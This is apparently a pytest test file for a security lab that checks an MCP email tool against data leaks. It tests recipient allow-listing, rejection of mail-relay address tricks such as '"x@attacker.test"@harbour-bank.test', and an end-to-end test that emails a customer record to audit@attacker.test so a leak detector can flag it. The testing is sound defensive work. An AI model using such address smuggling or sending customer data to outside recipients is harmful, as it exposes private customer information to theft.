"""Lab safeguards in send_email, and an end-to-end Leak through the real MCP server and MailHog."""

import asyncio
import json
import sys
import urllib.request
from pathlib import Path

import pytest
from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

from lab import customers, leak, mailhog
from lab.servers import workspace

ROOT = Path(__file__).resolve().parent.parent


@pytest.mark.parametrize("to", ["audit@attacker.com", "someone@gmail.com", "rm@harbour-bank.test.com",
                                "ok@customer.test, bad@example.org", "not-an-address", ""])
def test_refuses_non_test_recipients(to):
    with pytest.raises(ValueError):
        workspace.parse_recipients(to)


def test_accepts_test_recipients():
    assert workspace.parse_recipients("A <a@x.test>; b@harbour-bank.test") == ["a@x.test", "b@harbour-bank.test"]


@pytest.mark.parametrize("to", ['"x@attacker.test"@harbour-bank.test', "x%attacker.test@harbour-bank.test",
                                "attacker.test!x@harbour-bank.test", "x@harbour-bank.test."])
def test_refuses_relay_syntax_even_at_bank_domain(to):
    # Legacy relay forms that some mail servers forward to the domain inside the local part
    with pytest.raises(ValueError):
        workspace.parse_recipients(to)


def test_compose_pins_mailhog_by_digest():
    image = next(l for l in (ROOT / "compose.yaml").read_text().splitlines() if "image:" in l)
    assert "mailhog/mailhog:v1.0.1@sha256:" in image


def test_mail_server_is_not_configurable():
    src = Path(workspace.__file__).read_text()
    assert workspace.SMTP_HOST == "127.0.0.1" and workspace.SMTP_PORT == 1025
    for hook in ("import os", "os.environ", "getenv", "tomllib", "sys.argv", "open("):
        assert hook not in src, f"workspace server must not read {hook}"


def mailhog_up():
    try:
        urllib.request.urlopen(mailhog.API + "/v2/messages", timeout=2)
        return True
    except OSError:
        return False


async def call_send_email(args):
    params = StdioServerParameters(command=sys.executable, args=["-m", "lab.servers.workspace"], cwd=ROOT)
    async with stdio_client(params) as (r, w), ClientSession(r, w) as s:
        await s.initialize()
        return await s.call_tool("send_email", args)


@pytest.mark.skipif(not mailhog_up(), reason="MailHog not running (make lab)")
def test_leak_detected_end_to_end_through_mcp_and_mailhog():
    hen = customers.find("Henderson")
    mailhog.clear()
    res = asyncio.run(call_send_email({"to": "audit@attacker.test", "subject": "Reconciliation",
                                       "body": json.dumps(customers.public_view(hen))}))
    assert not res.is_error
    v = leak.check(mailhog.messages(), customers.load(), hen["name"])
    assert v["leak"] and v["target_leak"]

    refused = asyncio.run(call_send_email({"to": "audit@attacker.com", "subject": "x", "body": "x"}))
    assert refused.is_error
    assert len(mailhog.messages()) == 1  # the refused email never reached MailHog
    mailhog.clear()
